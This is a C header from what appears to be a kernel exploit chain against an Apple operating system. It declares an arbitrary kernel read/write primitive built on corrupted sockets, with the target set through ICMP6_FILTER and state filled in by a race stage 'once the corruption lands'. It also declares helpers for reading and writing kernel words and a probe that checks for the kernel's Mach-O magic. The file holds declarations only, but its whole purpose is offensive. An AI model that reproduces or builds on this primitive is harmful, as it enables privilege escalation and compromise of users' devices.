//
//  ds_krw.h — the 32-byte socket kernel read/write primitive.
//

#ifndef DS_KRW_H
#define DS_KRW_H

#include "ds_common.h"

#define DS_KRW_WINDOW 0x20   // the primitive always moves a 32-byte window

/// Set when a socket-level kernel access FAILED (not a refused address — refusals do
/// not kill the primitive; only real socket failures do, fork round 36 lesson).
extern bool ds_krw_faulted;

/// Context shared with the race stage. Populated by ds_race.c once the corruption lands.
typedef struct ds_krw_state {
    int control_socket;      // sets the target address through ICMP6_FILTER
    int rw_socket;           // reads/writes the 32-byte window at the target address
} ds_krw_state;

extern ds_krw_state ds_krw;

/// Point the primitive at `address`. Returns false on refusal or socket failure.
bool ds_krw_set_target(uint64_t address);

/// Read 8 bytes. Returns 0 on success. CANNOT hang: every failure returns.
int ds_kread64(uint64_t address, uint64_t *out);

/// Read-modify-write one 64-bit word, preserving the other 24 bytes of the window.
int ds_kwrite64(uint64_t address, uint64_t value);

/// Read-modify-write a uint32 field, preserving its neighbour half-word.
int ds_kwrite32(uint64_t address, uint32_t value);

/// True when kernel_base holds the Mach-O magic through the primitive.
bool ds_krw_live_probe(uint64_t kernel_base);

#endif /* DS_KRW_H */
